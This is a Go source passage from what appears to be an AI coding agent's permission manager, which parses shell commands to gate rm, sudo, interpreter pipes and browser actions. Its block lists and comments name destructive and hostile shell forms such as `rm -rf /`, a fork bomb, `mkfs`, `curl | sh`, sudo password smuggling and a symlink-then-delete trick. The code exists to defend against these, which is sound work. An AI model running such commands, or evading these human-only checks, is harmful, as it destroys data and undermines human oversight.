var rebindNameArgRE = regexp.MustCompile(`^[A-Za-z_][A-Za-z0-9_]*=`)

// rebindingArgsUntrusted reports whether the arguments of a rebinding builtin
// may write a variable this scan cannot name, so the line trusts no binding.
// Unless the builtin is set, printf, print or wait (below), every argument must
// be a bare identifier, a NAME=value word, or exactly -r. Anything else is
// untrusted: `read -af`, `read $y`, `read 'f[0]'`, `unset -v t`, `declare -n r`.
//   - set also accepts +/- flag groups without an A (`set -euo pipefail`);
//   - printf and print are untrusted only when their first argument starts with
//     "-" or "$" (`printf -v "$y"`, `print -rvt`), or is a brace word holding a
//     "-" (`{-v,t}` expands to -v);
//   - wait is untrusted only when some argument starts with "-".
func rebindingArgsUntrusted(bin string, args []string) bool {
	switch bin {
	case "printf", "print":
		if len(args) == 0 {
			return false
		}
		first := args[0]
		return strings.HasPrefix(first, "-") || strings.HasPrefix(first, "$") ||
			(strings.HasPrefix(first, "{") && strings.Contains(first, "-"))
	case "wait":
		for _, a := range args {
			if strings.HasPrefix(a, "-") {
				return true
			}
		}
		return false
	}
	for _, a := range args {
		if isShellVarName(a) || rebindNameArgRE.MatchString(a) || a == "-r" {
			continue
		}
		if bin == "set" && (strings.HasPrefix(a, "-") || strings.HasPrefix(a, "+")) && !strings.Contains(a, "A") {
			continue
		}
		return true
	}
	return false
}

// commandPrefixWords run the command that follows them rather than being the
// command: the reserved `{`, the `command`, `builtin`, `time`, `noglob` and
// `nocorrect` modifiers, and a bare `-`.
var commandPrefixWords = map[string]bool{
	"{": true, "command": true, "builtin": true, "time": true,
	"noglob": true, "nocorrect": true, "-": true,
}

// commandWordBase returns the basename of the command a fragment runs and the
// words after it. It skips the prefix words above and any option (`-x`) that
// follows one, so `builtin read f` names `read` and `{ . x.sh; }` names `.`.
func commandWordBase(c parsedShellCommand) (string, []string) {
	i := 0
	for i < len(c.cmdWords) {
		w := c.cmdWords[i]
		if commandPrefixWords[w] || (i > 0 && strings.HasPrefix(w, "-")) {
			i++
			continue
		}
		break
	}
	if i >= len(c.cmdWords) {
		return "", nil
	}
	return filepath.Base(c.cmdWords[i]), c.cmdWords[i+1:]
}

// shellRebindingBuiltins are builtins/keywords that change a variable's value
// (or remove it) through a bare name argument rather than a NAME=value word.
var shellRebindingBuiltins = map[string]bool{
	"read": true, "printf": true, "print": true, "mapfile": true, "readarray": true,
	"getopts": true, "unset": true, "for": true, "select": true,
	"declare": true, "typeset": true, "local": true, "export": true,
	"readonly": true, "let": true, "eval": true, "wait": true, "set": true,
}

func isShellVarName(s string) bool {
	if s == "" {
		return false
	}
	for i, r := range s {
		if r == '_' || unicode.IsLetter(r) || (i > 0 && unicode.IsDigit(r)) {
			continue
		}
		return false
	}
	return true
}

// mktempVarTarget reports whether t is exactly `$NAME` or `${NAME}` for a NAME
// in vars. A subpath (`$NAME/x`) is deliberately NOT covered: if mktemp failed,
// NAME is empty and `rm -rf "$NAME/etc"` would become `rm -rf /etc`, whereas a
// bare empty `$NAME` is just `rm -rf ""`, which removes nothing.
func mktempVarTarget(t string, vars map[string]bool) bool {
	if len(vars) == 0 {
		return false
	}
	name, ok := exactVarRefName(t)
	return ok && vars[name]
}

// exactVarRefName returns NAME when t is exactly `$NAME` or `${NAME}`, and false
// for anything else (a subpath, a suffix, a non-variable).
func exactVarRefName(t string) (string, bool) {
	if !strings.HasPrefix(t, "$") {
		return "", false
	}
	rest := t[1:]
	var name string
	if strings.HasPrefix(rest, "{") {
		end := strings.IndexByte(rest, '}')
		if end < 0 {
			return "", false
		}
		name, rest = rest[1:end], rest[end+1:]
	} else {
		end := 0
		for end < len(rest) && (rest[end] == '_' || rest[end] >= '0' && rest[end] <= '9' || rest[end] >= 'a' && rest[end] <= 'z' || rest[end] >= 'A' && rest[end] <= 'Z') {
			end++
		}
		name, rest = rest[:end], rest[end:]
	}
	return name, rest == ""
}

// dangerousRmReasonWith checks the rm targets in fields. tempVars comes from
// shellBindingsBefore: an exact `$NAME` in tempVars is a scratch dir and is
// skipped. Every other `$`, glob or substitution is refused.
func dangerousRmReasonWith(pm *PermissionManager, fields []string, tempVars map[string]bool, lineOK bool) string {
	if len(fields) == 0 || filepath.Base(fields[0]) != "rm" {
		return ""
	}
	hasForce, hasRecursive := false, false
	var targets []string
	for i := 1; i < len(fields); i++ {
		arg := fields[i]
		if arg == "--" {
			targets = append(targets, fields[i+1:]...)
			break
		}
		if strings.HasPrefix(arg, "--") {
			switch arg {
			case "--force":
				hasForce = true
			case "--recursive":
				hasRecursive = true
			}
			continue
		}
		if strings.HasPrefix(arg, "-") && len(arg) > 1 {
			for _, c := range arg[1:] {
				if c == 'f' {
					hasForce = true
				} else if c == 'r' || c == 'R' {
					hasRecursive = true
				}
			}
			continue
		}
		targets = append(targets, arg)
	}
	if !hasForce && !hasRecursive {
		return ""
	}
	if pm == nil || pm.workDir == "" {
		return ""
	}
	for _, t := range targets {
		if mktempVarTarget(t, tempVars) {
			continue
		}
		// A glob, variable or substitution has no single path to scope-check:
		// the shell decides the real targets, so the judge's "inside the roots"
		// reading cannot be verified. Refuse rather than guess.
		if strings.ContainsAny(t, "*?[]{}$`~") {
			if tempGlobRmAllowed(pm, t, lineOK) {
				continue
			}
			return fmt.Sprintf("rm target %q is a glob, variable or substitution and cannot be scope-checked", t)
		}
		resolved := resolvePath(t, pm.relBase())
		if !isWithinAllowedScope(pm, resolved) {
			return fmt.Sprintf("rm target %q resolves outside allowed scope", t)
		}
		// Deleting INSIDE a root is in scope; deleting the root itself, the
		// project directory (or a parent of it), or repository metadata is not
		// something a judge's word or a prefix rule should grant. Paths are
		// symlink-resolved and compared with the filesystem's own case rules,
		// so neither a symlink nor ".GIT"/"/Users/X" spelling slips past.
		clean := canonicalPath(resolved)
		wd := canonicalPath(pm.workDir)
		if pathsEqual(clean, wd) || pathUnder(wd, clean) {
			return fmt.Sprintf("rm target %q is the project directory or a parent of it", t)
		}
		scopeRoot := ""
		for _, root := range pm.AllowedRoots() {
			cr := canonicalPath(root)
			if pathsEqual(clean, cr) {
				return fmt.Sprintf("rm target %q is an allowed root itself", t)
			}
			if pathUnder(clean, cr) && len(cr) > len(scopeRoot) {
				scopeRoot = cr
			}
		}
		// Only components BELOW the owning root count: a project checked out
		// under a directory that happens to be named ".git" is still deletable.
		below := clean
		if scopeRoot != "" {
			below = clean[len(scopeRoot):]
		}
		for _, part := range strings.Split(below, string(filepath.Separator)) {
			if strings.EqualFold(part, ".git") {
				return fmt.Sprintf("rm target %q is repository metadata", t)
			}
		}
	}
	return ""
}

// tempGlobRmAllowed reports whether a glob rm target is cleanup inside a temp
// folder (`rm -f /tmp/build-*`). The folder must be literal and absolute, and
// the glob may only sit in the last element: a glob in the folder could expand
// into any directory, or a symlink to one, before the scope check runs. The
// folder must not hold or be the project, or the glob could match it.
func tempGlobRmAllowed(pm *PermissionManager, target string, lineOK bool) bool {
	if !filepath.IsAbs(target) || strings.ContainsAny(target, "{}$`~()^#") {
		return false
	}
	dir, last := filepath.Split(target)
	if last == "" || strings.HasPrefix(last, ".") || (strings.HasPrefix(last, "[") && strings.Contains(last, ".")) {
		return false
	}
	if strings.ContainsAny(dir, "*?[]") {
		return false
	}
	isSep := func(r rune) bool { return r == '/' || r == '\\' }
	for _, part := range strings.FieldsFunc(dir, isSep) {
		if part == ".." || strings.EqualFold(part, ".git") {
			return false
		}
	}
	folder := canonicalPath(dir)
	if !isTempDir(folder) {
		return false
	}
	for _, part := range strings.FieldsFunc(folder, isSep) {
		if strings.EqualFold(part, ".git") {
			return false
		}
	}
	wd := canonicalPath(pm.workDir)
	if pathsEqual(wd, folder) || pathUnder(wd, folder) {
		return false
	}
	if !lineOK && !isExactTempRoot(folder) {
		return false
	}
	return !protectedRootMatches(pm, folder, last)
}

// isExactTempRoot reports whether the canonical path p is itself a temp root.
func isExactTempRoot(p string) bool {
	for _, r := range tempRootsForGOOS(runtime.GOOS) {
		if pathsEqual(p, canonicalPath(r)) {
			return true
		}
	}
	return false
}

// protectedRootMatches reports whether the glob last, expanding in folder, could
// match an allowed root below it (`rm -rf /tmp/sha*` with /tmp/shared-x allowed).
// A root that is itself a temp root does not count.
func protectedRootMatches(pm *PermissionManager, folder, last string) bool {
	fold := func(s string) string {
		if runtime.GOOS == "darwin" || runtime.GOOS == "windows" {
			return strings.ToLower(s)
		}
		return s
	}
	for _, root := range pm.AllowedRoots() {
		cr := canonicalPath(root)
		if isExactTempRoot(cr) || !pathUnder(cr, folder) {
			continue
		}
		child := strings.SplitN(cr[len(folder)+1:], string(filepath.Separator), 2)[0]
		if strings.Contains(last, "[") {
			return true
		}
		if ok, err := filepath.Match(fold(last), fold(child)); ok || err != nil {
			return true
		}
	}
	return false
}

// deepGlobRmSafeCommands are the only commands a line may use when a glob rm sits
// below a temp root. A glob there could match a symlink this same line creates
// (`ln -s ~ /tmp/l && rm -rf /tmp/l/*`), so anything that can create a link is
// left out on purpose.
var deepGlobRmSafeCommands = map[string]bool{"rm": true, "echo": true, "cd": true, "ls": true, "pwd": true, "sleep": true, "true": true}

// rmLineAllowsDeepGlob reports whether every fragment of the line is a bare,
// safe command with no environment assignments.
func rmLineAllowsDeepGlob(parsed []parsedShellCommand) bool {
	for _, c := range parsed {
		if len(c.envVars) > 0 || len(c.cmdWords) == 0 || !deepGlobRmSafeCommands[c.cmdWords[0]] {
			return false
		}
	}
	return true
}

// canonicalPath cleans p and resolves symlinks. A path that does not exist yet
// resolves through its nearest existing ancestor, so rm of a missing target is
// still judged by where it WOULD live.
func canonicalPath(p string) string {
	p = filepath.Clean(p)
	rest := ""
	for cur := p; ; {
		if real, err := filepath.EvalSymlinks(cur); err == nil {
			return filepath.Join(real, rest)
		}
		parent := filepath.Dir(cur)
		if parent == cur {
			return p
		}
		rest = filepath.Join(filepath.Base(cur), rest)
		cur = parent
	}
}

// pathsEqual compares cleaned paths, case-insensitively on the platforms whose
// default filesystems are case-insensitive.
func pathsEqual(a, b string) bool {
	if runtime.GOOS == "darwin" || runtime.GOOS == "windows" {
		return strings.EqualFold(a, b)
	}
	return a == b
}

// pathUnder reports whether child is strictly inside parent. The root "/" is
// handled explicitly: parent+sep would be "//" and match nothing.
func pathUnder(child, parent string) bool {
	prefix := parent
	if !strings.HasSuffix(prefix, string(filepath.Separator)) {
		prefix += string(filepath.Separator)
	}
	if len(child) <= len(prefix) {
		return false
	}
	return pathsEqual(child[:len(prefix)], prefix)
}

func isHardBlockedCommand(command string) bool {
	compact := strings.Join(splitShellFields(command), " ")
	if compact == "rm -rf /" || compact == "rm -fr /" || strings.Contains(command, ":(){ :|:& };:") {
		return true
	}
	if pipesIntoInterpreter(command) {
		return true
	}
	// Inline secrets and chained elevation never reach the masked prompt: they
	// are hard denies, not asks.
	if inlineElevationSecret(command) || chainedElevation(command) {
		return true
	}
	// Hard-block destructive and exfiltration patterns
	blockedPatterns := []string{
		"dd if=", "mkfs", // disk/partition write
		"; sudo", "&& sudo", "| sudo", // privilege escalation chains
	}
	for _, p := range blockedPatterns {
		if strings.Contains(command, p) {
			return true
		}
	}
	return false
}

// isElevationHead reports whether a command word invokes sudo or su.
func isElevationHead(word string) bool {
	switch path.Base(word) {
	case "sudo", "su":
		return true
	}
	return false
}

// leadingElevationCommand reports the raw command when a sudo/su head drives
// it, either directly or through transparent wrappers (env, command, nohup...).
// It walks the same peel chain as effectiveCommandWords because those wrappers
// are transparent to auto-permission: "env sudo whoami" peels to "whoami" and
// would otherwise take an automatic allow path. The check sits above every
// auto path in Decide.
func leadingElevationCommand(command string) (string, bool) {
	fields := splitShellFields(command)
	words := stripLeadingEnvAssignments(fields)
	// Keep the raw-head check.
	if len(words) > 0 && isElevationHead(words[0]) {
		return command, true
	}
	// Walk the leading transparent-wrapper peel chain: any head in the chain
	// that is sudo/su is an elevation ask.
	for _, eff := range effectiveCommandWords(fields) {
		if len(eff) > 0 && isElevationHead(eff[0]) {
			return command, true
		}
	}
	return "", false
}

// BrowserBoxStartRule is the static ask category for the browser tool's start
// action, which creates a cloud box. Like an elevation ask it is human-only: the
// auto-permission judge is never consulted for it, no allow rule or host list
// satisfies it, and it offers no always-allow choice. Only the human answer, or
// YOLO mode (which allows every call), lets it run.
const BrowserBoxStartRule = "browser.box_start"

// SetBrowserBoxLoginStateDetail sets the resolver the box-start ask uses to
// name the saved login state the box will restore. Pass nil to clear it.
func (pm *PermissionManager) SetBrowserBoxLoginStateDetail(fn func() string) {
	pm.browserBoxLoginState = fn
}

// browserBoxLoginStateName is the assigned login state for the ask text, or "".
func (pm *PermissionManager) browserBoxLoginStateName() string {
	if pm.browserBoxLoginState == nil {
		return ""
	}
	return pm.browserBoxLoginState()
}

// IsBrowserBoxStartRequest reports whether req is the box start ask.
func IsBrowserBoxStartRequest(req PermissionRequest) bool {
	return req.ToolName == "browser" && req.Rule == BrowserBoxStartRule
}

// BrowserEscapeHatchRule is the human-only ask category for the browser tool's
// eval, cdp and command actions. They can run arbitrary page code or raw DevTools
// methods, so no allow rule, host list or auto-permission judge may satisfy them.
const BrowserEscapeHatchRule = "browser.escape_hatch"

// IsBrowserEscapeHatchRequest reports whether req is a raw browser escape hatch.
func IsBrowserEscapeHatchRequest(req PermissionRequest) bool {
	return req.ToolName == "browser" && req.Rule == BrowserEscapeHatchRule
}

// IsLoginStateRequest reports whether req is an ask for a browser login-state
// path, from a file tool (rule tool.<name>.login_state) or from bash (rule
// bash.prefix.permission.login_state). Such asks are human-only, like elevation
// and box start: no judge may satisfy them, no always-choice is offered, and an
// allow-always answer persists nothing. Matching on the Rule keeps the check
// usable from any host that holds only the request fields.
func IsLoginStateRequest(req PermissionRequest) bool {
	return strings.HasSuffix(req.Rule, ".login_state")
}

// loginStateCaseFold reports whether login-state matching ignores case. APFS
// (the macOS default) and NTFS resolve Browse/Login-States to the same directory,
// so a case-sensitive segment match there is a bypass. Linux filesystems are
// case-sensitive by default, so the match stays exact there. This is the twin of
// caseFoldLoginStates in internal/redact.
func loginStateCaseFold() bool {
	return runtime.GOOS == "darwin" || runtime.GOOS == "windows"
}

// loginStateSegmentHitFold reports whether clean (a slash-separated, cleaned path)
// names the login-state directory at a segment boundary. fold lowers both sides
// first. ASCII-only lowering is enough for the fixed segment, and ToLower is what
// the redact twin uses too.
func loginStateSegmentHitFold(clean string, fold bool) bool {
	if fold {
		clean = strings.ToLower(clean)
	}
	return pathUnderSensitiveDir(clean, loginStateSegment+"/")
}

// mentionsLoginStatesFold is mentionsLoginStates with the case fold made explicit.
// The text is lowered before the search, so every index it computes is into the
// lowered copy and stays consistent with the boundary byte checks.
func mentionsLoginStatesFold(text string, fold bool) bool {
	text = filepath.ToSlash(text)
	if fold {
		text = strings.ToLower(text)
	}
	for i := 0; ; {
		j := strings.Index(text[i:], loginStateSegment)
		if j < 0 {
			return false
		}
		end := i + j + len(loginStateSegment)
		if end == len(text) || text[end] == '/' || !loginStateNameByte(text[end]) {
			return true
		}
		i = end
	}
}

// IsElevationRequest reports whether req was raised by a leading sudo/su. Such
// asks are human-only: no automatic path (judge, allow rule, prefix or YOLO)
// may satisfy them.
func IsElevationRequest(req PermissionRequest) bool {
	return req.ToolName == "bash" && req.ElevationCommand != ""
}

// inlineElevationSecret reports the forms that smuggle a password onto stdin
// or through an askpass helper instead of the masked prompt. SUDO_ASKPASS is
// kept as a raw substring (an env assignment name); -S/--stdin are detected
// by tokenizing flags after a sudo head so a quoted "sudo -S" used as data in
// an argument is not a false positive.
func inlineElevationSecret(command string) bool {
	if strings.Contains(command, "SUDO_ASKPASS=") {
		return true
	}
	for _, eff := range effectiveCommandWords(splitShellFields(command)) {
		for i, w := range eff {
			if path.Base(w) != "sudo" {
				continue
			}
			for _, flag := range eff[i+1:] {
				if !strings.HasPrefix(flag, "-") || flag == "-" || flag == "--" {
					break // reached the wrapped command (or end of flags)
				}
				if flag == "--stdin" || strings.HasPrefix(flag, "--stdin=") ||
					(!strings.HasPrefix(flag, "--") && strings.ContainsRune(flag[1:], 'S')) {
					return true
				}
			}
		}
	}
	return false
}

// chainedElevation reports a `;`, `&&` or `|` followed by a command driven by
// sudo/su, including behind transparent wrappers (`; env sudo whoami`).
func chainedElevation(command string) bool {
	fields := splitShellFields(command)
	for i := 0; i+1 < len(fields); i++ {
		f := fields[i]
		if f != ";" && f != "&&" && f != "|" && !strings.HasSuffix(f, ";") {
			continue
		}
		if _, elevated := leadingElevationCommand(strings.Join(fields[i+1:], " ")); elevated {
			return true
		}
	}
	return false
}

// isInterpreterName reports whether name (a command word, possibly an absolute
// path) invokes a shell or other interpreter whose stdin a pipe would turn into
// executed code: bash/sh/perl/python*.
func isInterpreterName(name string) bool {
	base := filepath.Base(name)
	switch base {
	case "bash", "sh", "perl":
		return true
	}
	return strings.HasPrefix(base, "python")
}

// isInterpreterScriptFlag reports whether flag is a short option that makes an
// interpreter treat its NEXT argument as code (bash/sh/python `-c`, perl `-e`),
// including bundled forms such as `-lc`. Long options and unrelated flags
// (`-n`, `-x`, `-E`) are ignored.
func isInterpreterScriptFlag(flag string) bool {
	if len(flag) < 2 || flag[0] != '-' || strings.HasPrefix(flag, "--") {
		return false
	}
	return strings.ContainsRune(flag[1:], 'c') || strings.ContainsRune(flag[1:], 'e')
}

// pipesIntoInterpreter reports whether command pipes (`|` or `|&`) into bash,
// sh, perl or any python* — the classic `curl ... | sh` remote-code-execution
// shape. `||` is a logical OR, not a pipe.
//
// The command is tokenized first, so a `|` INSIDE QUOTES is not treated as a
// pipe: `grep -E 'foo|python'` is a regex alternation and `rg "sh|bash"` is a
// pattern, not code. Real pipes still match with or without spaces
// (`curl x |bash`, `curl x |& sh`, `cat s.py | python3`), and an interpreter
// that re-parses its own script argument (`bash -c "curl x | bash"`) is scanned
// recursively because that inner pipe really does execute.
func pipesIntoInterpreter(command string) bool {
	tokens, err := tokenizeShell(command)
	if err != nil {
		// Unbalanced quotes/parens: the shell would reject this too. Fall back
		// to the raw scan so a malformed pipe chain cannot slip through.
		return rawPipesIntoInterpreter(command)
	}
	return tokensPipeIntoInterpreter(tokens)
}

func tokensPipeIntoInterpreter(tokens []shellToken) bool {
	atCommandStart := true
	for i := 0; i < len(tokens); i++ {
		t := tokens[i]
		switch t.typ {
		case tokRedir:
			// A redirection operator sits between words without ending the
			// command that owns them.
			continue
		case tokWord:
			if !atCommandStart {
				continue
			}
			// Leading VAR=VAL assignments are part of the command prefix, not
			// the command word itself.
			if isEnvAssignment(t.value) {
				continue
			}
			atCommandStart = false
			if isInterpreterName(t.value) {
				if script, ok := interpreterInlineScript(tokens[i+1:]); ok && pipesIntoInterpreter(script) {
					return true
				}
			}
		case tokSubst, tokArith:
			// A command substitution is real code: an interpreter pipe inside
			// it executes.
			if pipesIntoInterpreter(t.value) {
				return true
			}
		case tokOp, tokLeftParen, tokRightParen:
			if t.typ == tokOp && t.value == "|" {
				j := i + 1
				if j < len(tokens) && tokens[j].typ == tokOp && tokens[j].value == "&" {
					j++ // `|&` tokenizes as "|" then "&"
				}
				if j < len(tokens) && tokens[j].typ == tokWord && isInterpreterName(tokens[j].value) {
					return true
				}
			}
			atCommandStart = true
		}
	}
	return false
}

// interpreterInlineScript returns the argument an interpreter re-parses as code
// (`bash -c`, `sh -c`, `python -c`, `perl -e`, and bundles like `-lc`). It only
// looks within the current command segment, so a flag after a `|` belongs to the
// next command and is ignored.
func interpreterInlineScript(rest []shellToken) (string, bool) {
	for i := 0; i < len(rest); i++ {
		switch rest[i].typ {
		case tokOp, tokLeftParen, tokRightParen:
			return "", false
		case tokWord:
			if isInterpreterScriptFlag(rest[i].value) && i+1 < len(rest) && rest[i+1].typ == tokWord {
				return rest[i+1].value, true
			}
		}
	}
	return "", false
}

// isEnvAssignment reports whether word is a leading `NAME=value` shell
// assignment (NAME a valid identifier), which prefixes a command rather than
// being its command word.
func isEnvAssignment(word string) bool {
	eq := strings.IndexByte(word, '=')
	if eq <= 0 {
		return false
	}
	for i, r := range word[:eq] {
		if r == '_' || unicode.IsLetter(r) || (i > 0 && unicode.IsDigit(r)) {
			continue
		}
		return false
	}
	return true
}

// rawPipesIntoInterpreter is the pre-tokenizer scan, kept only as the fallback
// for input the tokenizer cannot parse. It is deliberately conservative and
// scans inside quotes.
func rawPipesIntoInterpreter(command string) bool {
	for i := 0; i < len(command); i++ {
		if command[i] != '|' {
			continue
		}
		if i+1 < len(command) && command[i+1] == '|' {
			i++ // skip the second '|' of "||"
			continue
		}
		j := i + 1
		if j < len(command) && command[j] == '&' {
			j++
		}
		for j < len(command) && (command[j] == ' ' || command[j] == '\t') {
			j++
		}
		k := j
		for k < len(command) && !strings.ContainsRune(" \t\n;&|()<>'\"`", rune(command[k])) {
			k++
		}
		if isInterpreterName(command[j:k]) {
			return true
		}
	}
	return false
}

func IsAllowedPlanWritePath(path string) bool {
	clean := filepath.ToSlash(filepath.Clean(path))
	base := filepath.Base(clean)
	if base == "PLAN.md" || strings.HasSuffix(base, ".plan.md") {
		return true
	}
	if strings.HasPrefix(clean, "plans/") || strings.Contains(clean, "/plans/") {
		return true
	}
	if strings.HasPrefix(clean, "docs/plans/") || strings.Contains(clean, "/docs/plans/") {
		return true
	}
	return false
}

func IsAllowedReviewWritePath(path string) bool {
	clean := filepath.ToSlash(filepath.Clean(path))
	base := filepath.Base(clean)
	if base == "REVIEW.md" || strings.HasSuffix(base, ".review.md") {
		return true
	}
	if strings.HasPrefix(clean, "reviews/") || strings.Contains(clean, "/reviews/") {
		return true
	}
	return false
}

// Shell parsing and validation structures and functions

type shellTokenType int

const (
	tokWord       shellTokenType = iota
	tokOp                        // &&, ||, ;, &, |
	tokRedir                     // >, >>, <, 2>, &>, etc.
	tokSubst                     // $(...) or `...`
	tokArith                     // $((...)) arithmetic expansion
	tokLeftParen                 // (
	tokRightParen                // )
)

type shellToken struct {
	typ   shellTokenType
	value string
	// glued: no whitespace separates this token from the previous one, so both
	// are parts of one shell word (`DB="$(cmd)"` → word "DB=" + glued subst).
	// Tracked only around substitutions, where the tokenizer splits a word.
	glued bool
}

type parsedShellCommand struct {
	envVars           []string // "KEY=VAL"
	cmdWords          []string // command and its arguments (e.g. ["go", "test", "./..."])
	redirections      []string // target paths
	stdinRedirections []string // target paths feeding stdin (e.g. "< file", "0< file")
	loopVars          []string // for/select loop variables bound by a header dropped just before this fragment
	parenFollows      bool     // the fragment was ended by "("
	expansionAssigns  bool     // the line has a ${NAME:=…} or ${NAME=…} expansion, which can assign NAME even when this fragment is skipped
	openingMktemp     string   // NAME the line's first statement binds to a fresh `mktemp -d` (openingMktempRE), "" if none; set on every fragment of the parse
}

// expansionAssignRE matches a ${…=…} parameter expansion in a raw command line:
// the shape that can assign its variable (`${f:=/etc}`, `${f=/etc}`, `${f::=/etc}`).
var expansionAssignRE = regexp.MustCompile(`\$\{[^}]*=`)

// openingMktempRE matches a command line that starts with `NAME=$(mktemp -d)`
// (or backticks) and ends that statement with `&&`, `;` or a newline, so the
// assignment is the first thing that runs. The name is the capture. Anything
// before it (`false && NAME=…`), or a `|` or `)` after it, does not match.
var openingMktempRE = regexp.MustCompile(`^\s*([A-Za-z_][A-Za-z0-9_]*)="?(?:\$\(mktemp -d\)|` + "`mktemp -d`" + `)"?[ \t]*(?:&&|;|\n)`)

func parseShellCommandLine(commandLine string) ([]parsedShellCommand, error) {
	tokens, err := tokenizeShell(commandLine)
	if err != nil {
		return nil, err
	}

	var commands []parsedShellCommand
	var currentTokens []shellToken
	// Loop variables of for/select headers, which the state machine drops. They
	// are re-attached to the next emitted fragment so mktempVarsBefore sees the
	// rebinding.
	var pendingLoopVars []string
	forVarSeen := false

	emitCommand := func() {
		if len(currentTokens) > 0 {
			cmd := parseSingleCommandTokens(currentTokens)
			if cmd != nil {
				cmd.loopVars = pendingLoopVars
				pendingLoopVars = nil
				commands = append(commands, *cmd)
			}
			currentTokens = nil
		}
	}

	// Shell reserved words that introduce a new command body without an
	// intervening operator token (e.g. "do rm -rf /" inside a for/while
	// loop, "then rm -rf /" inside an if, or the condition command after
	// if/elif/while/until). Without splitting here, the banned command
	// becomes a trailing word of the keyword's own fragment instead of a
	// fragment's leading word, so matchBashPrefixRule never sees it and
	// the deny short-circuit is skipped. Block terminators (fi/done/esac)
	// and leading "!" negation are dropped the same way so they never
	// surface as bogus command prefixes that trigger permission asks.
	//
	// `for`/`select`/`case` are deliberately NOT members here: dropping just
	// the keyword would leave the loop variable or case subject as the
	// fragment prefix. They are handled by the structured state machine below
	// (stForHeader/stCaseHeader/stCasePattern), which drops the whole header
	// and still evaluates the body. Adding them here would reintroduce the
	// bogus-prefix ask.
	bodyIntroKeywords := map[string]bool{
		"do": true, "then": true, "else": true, "elif": true,
		"if": true, "while": true, "until": true,
		"fi": true, "done": true, "esac": true,
		"!": true,
	}

	// `for`/`select` headers and `case` arms are shell syntax, not commands.
	// Their header words — the loop variable, `in`, the literal list, the case
	// subject, and the pattern labels — are not executables. Left in the token
	// stream they surfaced as bogus fragments (`for`, `case`, a list word, a
	// numeric arithmetic operand) whose prefixes forced a needless permission
	// ask and a misleading "unknown command" verdict from the auto-permission
	// judge. Only the loop/arm BODY is a real command list, and it is still
	// parsed and evaluated below.
	//
	// `if`/`while`/`until` need no header handling: dropping the keyword leaves
	// the condition (`[`, `test`, `true`) as the fragment, which the capability
	// allowlist already covers.
	const (
		stNormal = iota
		stForHeader
		stCaseHeader
		stCasePattern
	)
	state := stNormal
	caseDepth := 0

	for i := 0; i < len(tokens); i++ {
		tok := tokens[i]

		if tok.typ == tokSubst {
			// A command substitution executes wherever it appears — including
			// inside a for/select header or a case subject/pattern — so it is
			// recursed into regardless of the current state.
			if sub, err := parseShellCommandLine(tok.value); err == nil {
				commands = append(commands, sub...)
			}
			if state == stNormal {
				currentTokens = append(currentTokens, tok)
			}
			continue
		}
		if tok.typ == tokArith {
			// Arithmetic expansion is not a command. Recurse only into nested
			// command substitutions inside the expression; the arith operands
			// themselves must never become a fragment (the old behavior leaked
			// "i+1" as a command prefix from `i=$((i+1))`).
			appendSubstCommands(tok.value, &commands)
			continue
		}

		switch state {
		case stForHeader:
			// Drop the loop variable, `in`, and the literal list. The header
			// ends at `do`, or at an operator for a header-less form
			// (`for f; do ...`) or a malformed one.
			if tok.typ == tokOp || (tok.typ == tokWord && tok.value == "do") {
				state = stNormal
			} else if !forVarSeen && tok.typ == tokWord {
				pendingLoopVars = append(pendingLoopVars, tok.value)
				forVarSeen = true
			}
			continue
		case stCaseHeader:
			// Drop `case` subject words until `in`.
			if tok.typ == tokWord && tok.value == "in" {
				state = stCasePattern
			}
			continue
		case stCasePattern:
			// Pattern labels (words, `|`, optional surrounding parens) end at
			// the ')' that opens the arm body. `esac` closes a case that has no
			// trailing arm terminator.
			if tok.typ == tokRightParen {
				state = stNormal
				continue
			}
			if tok.typ == tokWord && tok.value == "esac" {
				state = stNormal
				if caseDepth > 0 {
					caseDepth--
				}
			}
			continue
		}

		// state == stNormal
		if tok.typ == tokOp || tok.typ == tokLeftParen || tok.typ == tokRightParen {
			before := len(commands)
			emitCommand()
			if tok.typ == tokLeftParen && len(commands) > before {
				commands[len(commands)-1].parenFollows = true
			}
			if tok.typ == tokOp && tok.value == ";" && caseDepth > 0 &&
				i+1 < len(tokens) && tokens[i+1].typ == tokOp &&
				(tokens[i+1].value == ";" || tokens[i+1].value == "&") {
				// ";"+"&" covers the `;;`, `;&` and `;;&` arm terminators;
				// the next arm's pattern labels follow.
				i++
				state = stCasePattern
			}
			continue
		}
		if tok.typ == tokWord && len(currentTokens) == 0 {
			if bodyIntroKeywords[tok.value] {
				// Bare keyword at the start of a fragment: drop it and let the
				// following words form their own command fragment.
				if tok.value == "esac" && caseDepth > 0 {
					// A single-arm case may close with `;` instead of `;;`
					// (`case x in a) echo a; esac` is valid shell), so the
					// terminator never re-entered pattern state. Count the
					// closing keyword here too.
					caseDepth--
				}
				continue
			}
			switch tok.value {
			case "for", "select":
				state = stForHeader
				forVarSeen = false
				continue
			case "case":
				caseDepth++
				state = stCaseHeader
				continue
			}
		}
		currentTokens = append(currentTokens, tok)
	}
	emitCommand()

	// An unterminated control-flow header or pattern means the construct never
	// closed, so words were dropped and the fragment list no longer reflects
	// the command. Fail the parse (the caller then asks) rather than returning
	// a short list that could auto-allow an unparsed command.
	if state != stNormal || caseDepth != 0 {
		return nil, fmt.Errorf("unterminated shell control-flow construct")
	}

	if expansionAssignRE.MatchString(commandLine) {
		for i := range commands {
			commands[i].expansionAssigns = true
		}
	}
	// Assigned on every fragment, nested ones included, so a value a nested parse
	// set never survives into this line's list.
	opening := ""
	if m := openingMktempRE.FindStringSubmatch(commandLine); m != nil {
		opening = m[1]
	}
	for i := range commands {
		commands[i].openingMktemp = opening
	}
	return commands, nil
}

// appendSubstCommands recurses into every command substitution nested inside an
// arithmetic expression (`$(( $(cmd) + 1 ))`) so an executed inner command is
// still evaluated, while the arithmetic operands and operators themselves are
// never parsed as commands.
func appendSubstCommands(expr string, commands *[]parsedShellCommand) {
	tokens, err := tokenizeShell(expr)
	if err != nil {
		return
	}
	for _, tok := range tokens {
		switch tok.typ {
		case tokSubst:
			if sub, err := parseShellCommandLine(tok.value); err == nil {
				*commands = append(*commands, sub...)
			}
		case tokArith:
			appendSubstCommands(tok.value, commands)
		}
	}
}

// absorbFdDup extends a just-emitted redirect operator (e.g. ">", "2>") to
// include a trailing fd-duplication target like "&1", "&2" or "&-" (as in
// "2>&1"). i points at the last consumed rune of the operator; it returns the
// new index positioned at the last absorbed rune (so the caller's loop i++
// advances past it). When no fd-dup follows, i and op are unchanged.
func absorbFdDup(runes []rune, n, i int, op *string) int {
	if i+1 >= n || runes[i+1] != '&' {
		return i
	}
	j := i + 2
	for j < n && (unicode.IsDigit(runes[j]) || runes[j] == '-') {
